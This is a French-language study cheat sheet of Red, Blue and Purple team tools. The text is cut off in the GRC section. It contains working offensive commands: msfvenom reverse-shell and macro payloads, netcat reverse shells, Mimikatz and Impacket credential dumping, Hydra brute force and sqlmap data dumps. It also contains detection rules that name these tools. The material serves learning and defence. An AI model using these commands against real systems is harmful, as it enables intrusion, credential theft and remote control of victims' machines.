# Outils Cybersécurité / Synthèse Complète

> Mes notes récapitulatives sur les outils du métier. Organisés par fonction, avec contexte d'usage (Red/Blue/Purple), commandes types, et logique d'utilisation.

---

## Table des matières

1. [Comprendre Red / Blue / Purple Team](#1-comprendre-red--blue--purple-team)
2. [Outils de reconnaissance](#2-outils-de-reconnaissance)
3. [Outils de scan réseau](#3-outils-de-scan-réseau)
4. [Outils web (pentest applicatif)](#4-outils-web-pentest-applicatif)
5. [Outils d'exploitation](#5-outils-dexploitation)
6. [Outils de cracking et brute force](#6-outils-de-cracking-et-brute-force)
7. [Outils Active Directory / Réseau Interne](#7-outils-active-directory--réseau-interne)
8. [Outils de post-exploitation et C2](#8-outils-de-post-exploitation-et-c2)
9. [Outils défensifs / Blue Team](#9-outils-défensifs--blue-team)
10. [Outils Purple Team et automatisation](#10-outils-purple-team-et-automatisation)
11. [Outils GRC / Audit](#11-outils-grc--audit)
12. [Outils Cloud Security](#12-outils-cloud-security)
13. [Forensics et Incident Response](#13-forensics-et-incident-response)
14. [Cheat sheet / Quel outil pour quelle situation](#14-cheat-sheet--quel-outil-pour-quelle-situation)

---

## 1. Comprendre Red / Blue / Purple Team

Avant les outils, il faut comprendre les équipes qui les utilisent.

### Red Team / L'attaque

Simule un adversaire pour identifier les faiblesses. Mindset offensif. Objectif : prouver qu'une compromission est possible et démontrer son impact.

**Sous-catégories** :
- Pentest (audit autorisé avec scope défini)
- Red Team (émulation d'adversaire avancé)
- Bug Bounty (chasse aux vulnérabilités sur programmes publics)

### Blue Team / La défense

Détecte, prévient et répond aux attaques. Mindset défensif. Objectif : protéger l'organisation, monitorer en continu, répondre aux incidents.

**Sous-catégories** :
- SOC Analyst (monitoring SIEM, triage d'alertes)
- DFIR (Digital Forensics & Incident Response)
- Threat Hunting (chasse proactive aux menaces)
- Security Engineering (architecture défensive)

### Purple Team / La collaboration

Combine Red et Blue dans des exercices collaboratifs. Mindset apprentissage mutuel. Objectif : améliorer les capacités de détection en testant en temps réel.

**Activités** :
- Tabletop exercises
- Atomic Red Team (tests automatisés de détection)
- Adversary emulation (MITRE ATT&CK)
- Détection engineering

---

## 2. Outils de reconnaissance

La reconnaissance se divise en passive (sans toucher la cible) et active (interaction avec la cible).

### nmap / Le couteau suisse du scan

**Couleur** : Red (principalement) / Blue (audit interne)

**Quoi** : Scanner de ports et de services réseau. Le standard de l'industrie depuis 1997.

**Quand l'utiliser** :
- Démarrage de tout pentest réseau
- Identification de services exposés
- Détection de versions vulnérables
- Inventaire d'un réseau interne

**Commandes essentielles** :

```bash
# Découverte de hosts vivants (ping sweep)
nmap -sn 192.168.1.0/24

# Scan complet d'une cible
nmap -sV -sC -p- -T4 <IP>

# Scan furtif (SYN stealth)
nmap -sS -p- <IP>

# Détection d'OS et versions
nmap -A <IP>

# Scripts spécifiques (NSE)
nmap --script vuln <IP>
nmap --script smb-enum-shares -p 445 <IP>
nmap --script http-sql-injection <IP>

# Scan UDP (lent mais important)
nmap -sU --top-ports 1000 <IP>

# Output structuré pour parsing
nmap -sV -oA results <IP>  # produit .nmap, .gnmap, .xml
```

**Pourquoi nmap est incontournable** : Pas seulement un scanner. Avec ses 600+ scripts NSE, c'est un framework d'énumération complet.

---

### subfinder / Énumération de sous-domaines passive

**Couleur** : Red / Bug Bounty

**Quoi** : Énumération de sous-domaines via sources publiques (passive, ne touche pas la cible).

**Quand l'utiliser** :
- Démarrage de bug bounty
- Reconnaissance externe d'une entreprise
- Cartographie de la surface d'attaque

**Commandes** :

```bash
# Énumération de base
subfinder -d target.com -all

# Avec sortie
subfinder -d target.com -all -o subdomains.txt

# Avec sources spécifiques
subfinder -d target.com -sources crtsh,virustotal,shodan
```

**Pourquoi passif > actif** : Les sources publiques (Certificate Transparency logs, Shodan, etc.) ont déjà toutes les infos. Pas besoin d'envoyer des requêtes vers la cible.

---

### amass / Reconnaissance OWASP

**Couleur** : Red / Bug Bounty

**Quoi** : Énumération exhaustive de sous-domaines avec graphique de relations DNS.

```bash
# Énumération passive
amass enum -passive -d target.com

# Énumération active (DNS brute force)
amass enum -active -d target.com -w /usr/share/wordlists/subdomains.txt

# Visualisation des relations
amass viz -d3 -d target.com
```

**Quand utiliser amass vs subfinder** : `subfinder` est plus rapide, `amass` est plus exhaustif. En général : `subfinder` d'abord, puis `amass` si besoin de plus.

---

### theHarvester / OSINT email

**Couleur** : Red / Red Team

**Quoi** : Collecte des emails, sous-domaines, IPs, employés à partir de sources publiques.

```bash
# Collecte multi-sources
theHarvester -d target.com -b google,linkedin,bing,duckduckgo

# Export
theHarvester -d target.com -b all -f output.html
```

**Pourquoi** : Pour préparer un phishing ciblé ou un test d'authentification, j'ai besoin d'emails valides.

---

### Shodan / Censys / Le "Google des objets connectés"

**Couleur** : Red / Blue (audit de surface)

**Quoi** : Moteur de recherche d'appareils connectés à internet.

**Recherches utiles** :

```
# Sur shodan.io
ssl:target.com                    # Tous les serveurs avec leur certificat
hostname:target.com                # Tous les hosts du domaine
port:22 country:FR                 # Tous les SSH en France
"default password"                 # Recherche dans les banners
org:"Target Corp"                  # Tous les actifs d'une organisation
```

**Pourquoi** : Découvrir des actifs exposés que l'organisation ne sait même pas avoir (shadow IT).

---

### Maltego / OSINT graphique

**Couleur** : Red / Red Team / Investigation

**Quoi** : Outil de visualisation pour OSINT. Connecte les points entre emails, domaines, IPs, personnes.

**Quand l'utiliser** : Investigations approfondies, analyse d'un groupe d'attaquants, cartographie d'organisations criminelles.

---

## 3. Outils de scan réseau

### Wireshark / Analyse de paquets

**Couleur** : Blue / Red / Purple (universel)

**Quoi** : Analyseur de paquets réseau en temps réel. Le standard pour tout ce qui touche au trafic.

**Quand l'utiliser** :
- Analyse forensique d'une intrusion (PCAP)
- Debug d'une attaque MitM
- Identification de protocoles inconnus
- CTF (challenges réseau)

**Commandes et filtres essentiels** :

```bash
# Lancer la capture sur une interface
sudo wireshark -i eth0

# Filtres d'affichage utiles
http.request.method == "POST"        # Toutes les requêtes POST
tcp.port == 443                       # Trafic HTTPS
ip.src == 192.168.1.100               # Source spécifique
dns                                   # Tout le trafic DNS
http.request.uri contains "admin"     # URLs avec "admin"
tls.handshake                         # Handshakes TLS
```

**Capture côté CLI avec tcpdump (pas d'interface graphique disponible)** :

```bash
# Capture sur eth0, port 80, écrire dans fichier
sudo tcpdump -i eth0 -w capture.pcap port 80

# Filtrer par IP
sudo tcpdump -i eth0 host 192.168.1.10

# Capture verbose
sudo tcpdump -i eth0 -nn -v
```

**Pourquoi Wireshark est universel** : Pour comprendre ce qui se passe sur le réseau, il faut voir les paquets. Aucun outil ne remplace cette visibilité.

---

### masscan / Scanner ultra-rapide

**Couleur** : Red / Bug Bounty

**Quoi** : Scanner de ports comme nmap, mais 100x plus rapide. Conçu pour scanner l'internet entier.

```bash
# Scan rapide d'une plage
masscan 10.0.0.0/8 -p80,443,22 --rate=10000

# Scan complet d'une IP
masscan <IP> -p1-65535 --rate=1000
```

**Quand préférer masscan à nmap** : Quand tu scannes une grosse plage (/16 ou plus) et que tu veux juste savoir quels ports sont ouverts. Pour l'énumération détaillée, repasser ensuite avec nmap.

---

### Nessus / OpenVAS / Scanners de vulnérabilités

**Couleur** : Blue (principalement) / Red

**Quoi** : Scanners automatisés qui identifient les CVE connues sur les systèmes.

**Quand l'utiliser** :
- Audit de vulnérabilités sur tout un parc
- Vérification de patch management
- Compliance (PCI-DSS exige des scans réguliers)

**Différence** :
- **Nessus** : commercial (Tenable), interface polie, base de signatures massive
- **OpenVAS** : open source, gratuit, moins ergonomique mais efficace

**Workflow** :
```
1. Configurer la cible (IP/plage)
2. Choisir le type de scan (basic / advanced / compliance)
3. Lancer le scan (peut prendre heures)
4. Analyser les résultats (Critical / High / Medium / Low)
5. Patcher selon priorité
```

---

## 4. Outils web (pentest applicatif)

### Burp Suite / Le proxy web ultime

**Couleur** : Red / Purple

**Quoi** : Proxy HTTP qui intercepte et permet de modifier les requêtes web. L'outil central du pentest web.

**Voir le wiki Burp dédié pour le détail complet.**

**Modules clés** :
- **Proxy** : interception en temps réel
- **Repeater** : rejouer/modifier des requêtes manuellement
- **Intruder** : automatisation (fuzzing, brute force)
- **Decoder** : encodage/décodage (Base64, URL, etc.)
- **Scanner** (Pro) : détection automatique de vulnérabilités

**Quand utiliser Burp** : Toute mission impliquant une application web. Du CTF au pentest en passant par le bug bounty.

---

### OWASP ZAP / L'alternative open source à Burp

**Couleur** : Red / Blue (DevSecOps)

**Quoi** : Proxy web open source, équivalent à Burp Community avec scanner actif gratuit.

```bash
# Lancer ZAP
zaproxy

# Mode automatisé pour CI/CD
zap-baseline.py -t https://target.com -r report.html
```

**Quand préférer ZAP à Burp** :
- Budget zéro (ZAP est 100% gratuit)
- Intégration CI/CD (ZAP a une API et des scripts)
- Préférence personnelle

---

### ffuf / Le fuzzer ultra-rapide

**Couleur** : Red / Bug Bounty

**Quoi** : Outil de fuzzing HTTP. Brute force de répertoires, paramètres, sous-domaines, vhosts.

**Commandes essentielles** :

```bash
# Brute force de répertoires
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403

# Brute force de sous-domaines
ffuf -u https://target.com/ -H "Host: FUZZ.target.com" -w subdomains.txt -fs 4242

# Brute force de paramètres GET
ffuf -u "https://target.com/page?FUZZ=test" -w params.txt -fs 0

# Brute force de paramètres POST
ffuf -u https://target.com/login -X POST -d "username=admin&password=FUZZ" -w rockyou.txt -fc 401

# Avec extensions
ffuf -u https://target.com/FUZZ -w wordlist.txt -e .php,.html,.txt,.bak
```

**Options critiques** :
- `-mc` : Match codes (codes HTTP à conserver)
- `-fc` : Filter codes (codes HTTP à exclure)
- `-fs` : Filter size (filtrer par taille de réponse)
- `-mr` : Match regex (filtrer par regex dans la réponse)

**Pourquoi ffuf > gobuster** : Plus rapide, plus de fonctionnalités, meilleur pour les attaques modernes (POST fuzzing, vhost, etc.).

---

### gobuster / Brute force de répertoires

**Couleur** : Red / Bug Bounty

**Quoi** : Alternative à ffuf, plus simple mais moins flexible.

```bash
# Répertoires
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt

# DNS subdomains
gobuster dns -d target.com -w subdomains.txt

# Vhosts
gobuster vhost -u https://target.com -w subdomains.txt
```

---

### nikto / Scanner web rapide

**Couleur** : Red

**Quoi** : Scanner web qui détecte les configurations dangereuses et vulnérabilités connues.

```bash
nikto -h https://target.com
nikto -h https://target.com -o report.html
```

**Limitation** : Bruyant (génère beaucoup de logs), à utiliser uniquement en CTF ou avec autorisation explicite. Pas de finesse contre les WAF.

---

### whatweb / wappalyzer / Identification de technologies

**Couleur** : Red

**Quoi** : Identifier les technologies utilisées par une application web (framework, CMS, librairies JS, serveur).

```bash
# CLI
whatweb https://target.com

# Browser extension (Wappalyzer) → plus visuel
```

**Pourquoi** : Connaître la stack permet de cibler les vulnérabilités spécifiques (WordPress plugins, Drupal, etc.).

---

### sqlmap / Le couteau suisse SQLi

**Couleur** : Red

**Quoi** : Automatise complètement les attaques par injection SQL.

```bash
# Test simple
sqlmap -u "https://target.com/product?id=1"

# Avec cookies (auth)
sqlmap -u "https://target.com/profile" --cookie="session=abc123"

# POST request depuis Burp
# Save request from Burp → request.txt
sqlmap -r request.txt

# Lister les bases
sqlmap -r request.txt --dbs

# Lister les tables d'une base
sqlmap -r request.txt -D target_db --tables

# Dump d'une table
sqlmap -r request.txt -D target_db -T users --dump

# Mode agressif
sqlmap -u "https://target.com/page?id=1" --level=5 --risk=3 --batch
```

**Quand utiliser sqlmap** : Après confirmation manuelle de la vulnérabilité avec Burp. Ne JAMAIS lancer sqlmap aveuglément sur une cible (très bruyant).

---

### wpscan / Pentest WordPress

**Couleur** : Red

**Quoi** : Énumération et exploitation spécifique WordPress.

```bash
# Énumération de base
wpscan --url https://target.com

# Énumération d'utilisateurs
wpscan --url https://target.com --enumerate u

# Énumération de plugins vulnérables
wpscan --url https://target.com --enumerate vp --api-token <TOKEN>

# Brute force
wpscan --url https://target.com --usernames admin --passwords rockyou.txt
```

**Pourquoi spécifique** : WordPress alimente 40% du web. Avoir un outil dédié vaut le coup.

---

## 5. Outils d'exploitation

### Metasploit Framework / Le couteau suisse de l'exploitation

**Couleur** : Red / Purple

**Quoi** : Framework qui contient des milliers d'exploits prêts à l'emploi.

**Commandes essentielles** :

```bash
# Lancer Metasploit
msfconsole

# Rechercher un exploit
msf > search type:exploit eternalblue
msf > search type:exploit cve:2017-0144

# Utiliser un exploit
msf > use exploit/windows/smb/ms17_010_eternalblue
msf > show options
msf > set RHOSTS 192.168.1.10
msf > set LHOST 192.168.1.50
msf > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf > run

# Une fois dans la session Meterpreter
meterpreter > sysinfo
meterpreter > getuid
meterpreter > hashdump
meterpreter > download /etc/passwd
meterpreter > screenshot
meterpreter > keyscan_start
```

**Pourquoi Metasploit reste pertinent** : Les exploits sont déjà écrits, testés, et intégrés. Gain de temps massif sur des CVE connues.

**Limitation** : Détecté par tous les EDR modernes. À utiliser uniquement en CTF, lab, ou avec techniques d'évasion avancées.

---

### searchsploit / Base d'exploits offline

**Couleur** : Red

**Quoi** : Recherche d'exploits dans la base ExploitDB en local.

```bash
# Recherche par mot-clé
searchsploit apache 2.4

# Mirror local d'un exploit
searchsploit -m exploits/linux/remote/47502.py

# Update de la base
searchsploit -u

# Recherche par CVE
searchsploit cve:2021-44228   # Log4Shell
```

**Pourquoi** : Pas besoin d'internet pour chercher. Utile pendant un pentest interne sans accès web.

---

### msfvenom / Génération de payloads

**Couleur** : Red

**Quoi** : Module Metasploit pour générer des payloads custom.

```bash
# Reverse shell Windows (executable)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o shell.exe

# Reverse shell Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o shell.elf

# Bind shell
msfvenom -p windows/shell_bind_tcp LPORT=4444 -f exe -o bind.exe

# Payload PHP web shell
msfvenom -p php/meterpreter_reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.php

# Macro Office malveillant
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f vba

# Avec encodeur pour bypass AV basique
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -e x86/shikata_ga_nai -i 10 -f exe -o shell.exe
```

**Avec listener côté attaquant** :

```bash
# Lancer un handler pour recevoir la connexion
msfconsole
msf > use exploit/multi/handler
msf > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf > set LHOST 192.168.1.50
msf > set LPORT 4444
msf > run
```

---

## 6. Outils de cracking et brute force

### Hashcat / Cracking GPU

**Couleur** : Red

**Quoi** : Outil de cracking de hashes le plus rapide au monde (utilise le GPU).

**Modes de hash courants** :

| Mode | Type de hash |
|---|---|
| 0 | MD5 |
| 100 | SHA-1 |
| 1400 | SHA-256 |
| 1700 | SHA-512 |
| 5600 | NTLMv2 (responder) |
| 13100 | Kerberos TGS (Kerberoasting) |
| 18200 | Kerberos AS-REP (AS-REP Roasting) |
| 1000 | NTLM (NT hash) |
| 1800 | sha512crypt (Linux /etc/shadow) |
| 22000 | WPA-PBKDF2 (Wi-Fi) |

**Commandes essentielles** :

```bash
# Attaque par dictionnaire
hashcat -m 0 -a 0 hashes.txt rockyou.txt

# Attaque par règles (modifications du dictionnaire)
hashcat -m 0 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Attaque par masque (pattern)
hashcat -m 0 -a 3 hashes.txt ?l?l?l?l?d?d?d?d
# ?l = lettre minuscule, ?u = majuscule, ?d = chiffre, ?s = symbole

# Attaque combinée (dictionnaire + masque)
hashcat -m 0 -a 6 hashes.txt rockyou.txt ?d?d?d?d

# Voir les hashes crackés
hashcat -m 0 hashes.txt --show
```

---

### John the Ripper / Le grand classique

**Couleur** : Red

**Quoi** : Cracker de hashes plus ancien que Hashcat, mais excellent pour les formats inhabituels.

```bash
# Auto-détection du format
john hashes.txt

# Format spécifique
john --format=Raw-MD5 --wordlist=rockyou.txt hashes.txt

# Voir les hashes crackés
john --show hashes.txt

# Avec règles
john --wordlist=rockyou.txt --rules hashes.txt
```

**Quand utiliser John vs Hashcat** :
- **Hashcat** si tu as un GPU (10-100x plus rapide)
- **John** si CPU uniquement, ou pour des formats exotiques (zip, rar, pdf, keepass)

---

### Hydra / Brute force online

**Couleur** : Red

**Quoi** : Brute force d'authentification sur des services en ligne (SSH, FTP, HTTP, RDP, etc.).

```bash
# SSH
hydra -l root -P rockyou.txt ssh://target.com

# FTP
hydra -l admin -P rockyou.txt ftp://target.com

# HTTP POST form
hydra -l admin -P rockyou.txt target.com http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"

# HTTP Basic Auth
hydra -L users.txt -P rockyou.txt target.com http-get /admin

# RDP
hydra -l administrator -P rockyou.txt rdp://target.com -t 4

# MySQL
hydra -l root -P rockyou.txt mysql://target.com
```

**Options critiques** :
- `-l` / Single username
- `-L` / Liste de usernames
- `-p` / Single password
- `-P` / Liste de passwords
- `-t` / Threads (4 par défaut, attention au rate limiting)
- `-f` / Stop dès qu'un combo fonctionne

---

### Medusa / Alternative à Hydra

**Couleur** : Red

```bash
medusa -h target.com -U users.txt -P rockyou.txt -M ssh
```

Plus rapide qu'Hydra dans certains cas, mais Hydra reste le standard.

---

## 7. Outils Active Directory / Réseau Interne

### BloodHound / Cartographie d'Active Directory

**Couleur** : Red / Blue (audit AD)

**Quoi** : Cartographie graphique d'AD pour trouver les chemins de compromission.

**Workflow** :

```bash
# Collecte avec bloodhound-python (depuis Linux)
bloodhound-python -u user1 -p Password123 -d target.local -ns 192.168.1.10 -c all

# Ou avec SharpHound (depuis Windows)
SharpHound.exe -c All

# Import dans BloodHound
# 1. Lancer Neo4j
sudo neo4j start

# 2. Ouvrir BloodHound
bloodhound

# 3. Drag and drop des fichiers .json générés

# 4. Requêtes utiles dans l'interface :
# - "Shortest paths to Domain Admins"
# - "Find Computers where Domain Users are Local Admin"
# - "Kerberoastable users"
# - "AS-REP Roastable users"
```

**Pourquoi BloodHound est révolutionnaire** : Avant lui, on devait énumérer AD manuellement. BloodHound trouve les chemins en quelques secondes.

---

### CrackMapExec (CME) / Pentest AD à grande échelle

**Couleur** : Red

**Quoi** : Swiss Army Knife du pentest AD. Énumère, exploite, et pivote sur SMB, LDAP, MSSQL, WinRM, SSH.

**Commandes essentielles** :

```bash
# Tester des credentials sur tout le réseau
cme smb 192.168.1.0/24 -u user1 -p Password123

# Pass-the-Hash
cme smb 192.168.1.0/24 -u admin -H aabbccddeeff112233445566

# Énumération SMB
cme smb 192.168.1.10 -u user1 -p Password123 --shares
cme smb 192.168.1.10 -u user1 -p Password123 --users
cme smb 192.168.1.10 -u user1 -p Password123 --groups
cme smb 192.168.1.10 -u user1 -p Password123 --loggedon-users

# Exécution de commandes (si admin)
cme smb 192.168.1.10 -u admin -p Password123 -x "whoami /all"

# Dump des hashes locaux (SAM)
cme smb 192.168.1.10 -u admin -p Password123 --sam

# Dump LSASS (extraction de creds)
cme smb 192.168.1.10 -u admin -p Password123 --lsa

# Recherche dans les fichiers SMB (spider)
cme smb 192.168.1.10 -u user1 -p Password123 --spider C$ --pattern password
```

---

### Responder / Capture de hashes NTLM

**Couleur** : Red

**Quoi** : Empoisonneur LLMNR/NBT-NS/MDNS. Capture les hashes NTLM des utilisateurs qui font des requêtes vers des noms inexistants.

```bash
# Lancer en écoute
sudo responder -I eth0 -wrf

# Options :
# -w : empoisonner via WPAD
# -r : empoisonner les réponses NetBIOS WSA
# -f : Empreintes des hôtes
```

**Pourquoi ça marche** : Sur un réseau Windows typique, des centaines de requêtes LLMNR/NBT-NS sont envoyées chaque heure pour résoudre des noms inexistants. Responder répond "c'est moi" et capture le hash NTLMv2 envoyé.

**Cracking du hash capturé** :
```bash
hashcat -m 5600 hash.txt rockyou.txt
```

---

### Impacket / Suite Python pour AD

**Couleur** : Red

**Quoi** : Collection de scripts Python pour interagir avec les protocoles Windows.

**Scripts essentiels** :

```bash
# Exécution distante (équivalent psexec.exe)
impacket-psexec administrator:Password123@192.168.1.10

# Avec Pass-the-Hash
impacket-psexec administrator@192.168.1.10 -hashes :aabbccddeeff112233445566

# Énumération Kerberos (Kerberoasting)
impacket-GetUserSPNs target.local/user1:Password123 -dc-ip 192.168.1.10 -request

# AS-REP Roasting
impacket-GetNPUsers target.local/ -usersfile users.txt -dc-ip 192.168.1.10 -no-pass -format hashcat

# Secretsdump (extraction de hashes du DC)
impacket-secretsdump administrator:Password123@192.168.1.10

# DCSync (avec un compte privilégié)
impacket-secretsdump -just-dc-user Administrator target.local/admin:Password@192.168.1.10

# Shell SMB
impacket-smbexec administrator:Password123@192.168.1.10
```

---

### Mimikatz / Extraction de credentials Windows

**Couleur** : Red / Red Team

**Quoi** : Extrait les credentials Windows en mémoire (LSASS process).

**Commandes essentielles** :

```
# Lancer en local Administrator
mimikatz.exe

# Élever les privilèges (SeDebugPrivilege)
mimikatz # privilege::debug

# Dump des credentials en mémoire
mimikatz # sekurlsa::logonpasswords

# Récupération des tickets Kerberos
mimikatz # sekurlsa::tickets /export

# Pass-the-Ticket (Golden Ticket)
mimikatz # kerberos::golden /domain:target.local /sid:S-1-5-21-... /aes256:<hash> /user:Administrator /ptt

# Pass-the-Hash
mimikatz # sekurlsa::pth /user:Administrator /domain:target.local /ntlm:aabbccddeeff
```

**Pourquoi Mimikatz est légendaire** : C'est l'outil qui a changé le paradigme de la sécurité Windows. Tous les EDR le détectent maintenant, mais ses techniques restent fondamentales.

---

## 8. Outils de post-exploitation et C2

### Cobalt Strike / Le standard Red Team commercial

**Couleur** : Red Team

**Quoi** : Framework C2 (Command & Control) commercial pour Red Team avancée. Le standard de l'industrie offensive.

**Caractéristiques** :
- Beacons furtifs (HTTP, HTTPS, DNS, SMB)
- Malleable C2 profiles (mimétisme de trafic légitime)
- Lateral movement intégré
- Génération de payloads (executables, DLLs, macros)
- Pivoting et SOCKS proxy

**Pourquoi commercial** : 7 000$ pour 1 an de licence. Utilisé par des unités gouvernementales et certains acteurs malveillants (versions craquées).

---

### Sliver / Alternative open source à Cobalt Strike

**Couleur** : Red Team

**Quoi** : C2 framework open source écrit en Go. Multi-OS, multi-protocoles.

```bash
# Lancer le serveur Sliver
sliver

# Générer un implant
sliver > generate --mtls 192.168.1.50:443 --os windows --arch amd64

# Lancer un listener
sliver > mtls --lport 443

# Une fois l'implant exécuté côté cible
sliver > sessions
sliver > use <session_id>
sliver (target) > shell
sliver (target) > screenshot
sliver (target) > download c:\Users\Documents\sensitive.docx
```

**Pourquoi Sliver** : Gratuit, moderne, moins détecté que Metasploit/Cobalt Strike par défaut.

---

### Empire / PowerShell post-exploitation

**Couleur** : Red Team

**Quoi** : Framework C2 basé sur PowerShell (et Python). Anciennement très populaire, maintenant moins maintenu.

---

### Netcat / Le "Swiss Army Knife" réseau

**Couleur** : Red / Blue / Universel

**Quoi** : Outil de réseau bas niveau, ouvre des connexions TCP/UDP.

**Usages** :

```bash
# Reverse shell (côté attaquant en écoute)
nc -lvnp 4444

# Reverse shell (côté victime)
nc 192.168.1.50 4444 -e /bin/bash
# Ou en mode "blind" sans -e :
mkfifo /tmp/p; cat /tmp/p | /bin/bash | nc 192.168.1.50 4444 > /tmp/p

# Bind shell (victime écoute, attaquant se connecte)
# Victime :
nc -lvnp 4444 -e /bin/bash
# Attaquant :
nc victim_ip 4444

# Transfert de fichier
# Receveur :
nc -lvnp 4444 > received_file.txt
# Envoyeur :
nc 192.168.1.10 4444 < file.txt

# Bannière d'un service (port scanning manuel)
nc -v target.com 80
```

**Pourquoi netcat est éternel** : Simple, fiable, pré-installé partout (ou installable en 1 sec).

---

## 9. Outils défensifs / Blue Team

### Splunk / Le SIEM de référence

**Couleur** : Blue

**Quoi** : Plateforme SIEM (Security Information and Event Management) qui collecte, indexe et analyse les logs.

**Quand l'utiliser** :
- SOC Analyst quotidien
- Investigation d'incident
- Threat hunting proactif
- Compliance (audits sur traçabilité)

**Recherches SPL (Splunk Processing Language) types** :

```spl
# Toutes les tentatives de login échouées
index=windows EventCode=4625

# Connexions VPN depuis pays inhabituel
index=vpn src_country!="France" 

# Détection de Mimikatz
index=windows EventCode=4688 (NewProcessName="*mimikatz*" OR NewProcessName="*sekurlsa*")

# Détection de PowerShell suspect
index=windows EventCode=4104 (ScriptBlockText="*Invoke-Mimikatz*" OR ScriptBlockText="*DownloadString*")

# Aggregation : top des sources d'alertes
index=alerts | stats count by src_ip | sort -count | head 20
```

---

### Elastic Stack (ELK) / Alternative open source

**Couleur** : Blue

**Quoi** : Stack composée d'Elasticsearch (stockage), Logstash (ingestion), Kibana (visualisation).

**Avantages sur Splunk** :
- Gratuit
- Très flexible
- Communauté massive

**Inconvénients** :
- Configuration plus complexe
- Moins user-friendly que Splunk

---

### Wazuh / Open source SIEM complet

**Couleur** : Blue

**Quoi** : SIEM + EDR open source basé sur OSSEC.

**Capacités** :
- Détection d'intrusion (HIDS)
- Analyse de logs
- File integrity monitoring (FIM)
- Compliance (PCI-DSS, GDPR, HIPAA)

```bash
# Installation rapide
curl -s https://packages.wazuh.com/4.5/wazuh-install.sh | sudo bash -s -- -a
```

---

### Suricata / IDS/IPS

**Couleur** : Blue

**Quoi** : Système de détection d'intrusion réseau qui analyse le trafic en temps réel.

```bash
# Lancer en mode IDS
suricata -c /etc/suricata/suricata.yaml -i eth0

# Mode logging
tail -f /var/log/suricata/fast.log
```

**Règles type** :
```
alert tcp any any -> any 80 (msg:"SQL Injection Attempt"; content:"UNION SELECT"; sid:1000001;)
alert tcp any any -> any 22 (msg:"SSH brute force"; threshold:type both, track by_src, count 5, seconds 60; sid:1000002;)
```

---

### Snort / L'IDS classique

**Couleur** : Blue

**Quoi** : Le premier IDS open source. Toujours utilisé, surtout dans des contextes industriels.

---

### Zeek (anciennement Bro) / Analyse de trafic

**Couleur** : Blue

**Quoi** : Plateforme d'analyse de trafic réseau. Plus orientée détection comportementale qu'IDS basé sur signatures.

```bash
# Analyser un PCAP
zeek -r capture.pcap

# Logs générés
ls *.log
# → conn.log, dns.log, http.log, ssl.log, etc.
```

---

### YARA / Détection de malware

**Couleur** : Blue / Forensics

**Quoi** : Outil de détection de malware basé sur des règles (patterns).

**Exemple de règle YARA** :

```yara
rule Mimikatz_String_Detection {
    meta:
        description = "Detects Mimikatz strings"
        author = "Pierre"
    
    strings:
        $s1 = "sekurlsa::logonpasswords"
        $s2 = "sekurlsa::tickets"
        $s3 = "mimikatz"
        $s4 = "kerberos::golden"
    
    condition:
        2 of them
}
```

```bash
# Scanner un fichier
yara rule.yar suspicious_file.exe

# Scanner un répertoire entier
yara -r rule.yar /tmp/
```

**Utilisé partout** : EDR, antivirus, threat hunting, malware analysis.

---

### Sigma / Règles SIEM universelles

**Couleur** : Blue / Purple

**Quoi** : Format de règles universal pour SIEM. Écrit une fois, traduit pour Splunk, Elastic, Sentinel, etc.

**Exemple de règle Sigma** :

```yaml
title: Suspicious PowerShell Encoded Command
status: stable
description: Detects suspicious PowerShell with encoded command
references:
  - https://attack.mitre.org/techniques/T1059/001/
logsource:
  product: windows
  service: powershell
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains: '-EncodedCommand'
  condition: selection
level: high
tags:
  - attack.execution
  - attack.t1059.001
```

```bash
# Conversion vers Splunk
sigma-cli convert -t splunk rule.yml

# Conversion vers Elastic
sigma-cli convert -t elastic rule.yml
```

---

## 10. Outils Purple Team et automatisation

### Atomic Red Team / Tests d'attaque automatisés

**Couleur** : Purple

**Quoi** : Bibliothèque de tests d'attaque atomiques (un test par technique MITRE ATT&CK).

**Workflow Purple Team** :

```
1. Blue Team active la détection sur une technique (ex: T1003.001 - LSASS Memory)
2. Red Team exécute un test Atomic correspondant
3. Vérification : la détection a-t-elle fonctionné ?
4. Si non : améliorer la règle de détection
5. Si oui : passer à la technique suivante
```

```powershell
# Installation
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics

# Lister les techniques disponibles
Invoke-AtomicTest T1003.001 -ShowDetailsBrief

# Exécuter un test
Invoke-AtomicTest T1003.001

# Cleanup
Invoke-AtomicTest T1003.001 -Cleanup
```

---

### CALDERA / Émulation d'adversaires automatisée

**Couleur** : Purple / Red Team

**Quoi** : Framework MITRE pour émuler des adversaires de manière automatisée.

**Capacités** :
- Choisir un profil d'attaquant (APT29, FIN7, etc.)
- Lancer automatiquement les techniques associées
- Mesurer ce qui est détecté/bloqué

---

### MITRE ATT&CK Navigator / Cartographie des techniques

**Couleur** : Purple / Universel

**Quoi** : Visualisation interactive de la matrice MITRE ATT&CK.

**Usage** :
- Cartographier les techniques utilisées par un acteur de menace
- Identifier les gaps de détection
- Prioriser les détections à implémenter

URL : https://mitre-attack.github.io/attack-navigator/

---

### Atomic Purple Team Framework

**Couleur** : Purple

**Quoi** : Méthodologie complète pour mener des exercices Purple Team structurés.

**Étapes** :
```
1. Planification : choisir un scénario (ex: ransomware FIN7)
2. Préparation : Red Team prépare le test, Blue Team active les détections
3. Exécution : tests Atomic en live
4. Hotwash : debrief immédiat (ce qui a marché, ce qui a manqué)
5. Improvement : améliorer les détections sur la base des résultats
6. Report : documenter et planifier les prochaines itérations
```

---

## 11. Outils GRC / Audit

### Nessus Compliance Scans

**Couleur** : GRC / Blue

**Quoi** : Nessus peut faire des scans de compliance (CIS, PCI-DSS, NIST, ISO).

```
Workflow :
1. Choisir un référentiel (CIS Benchmark, ISO 27001)
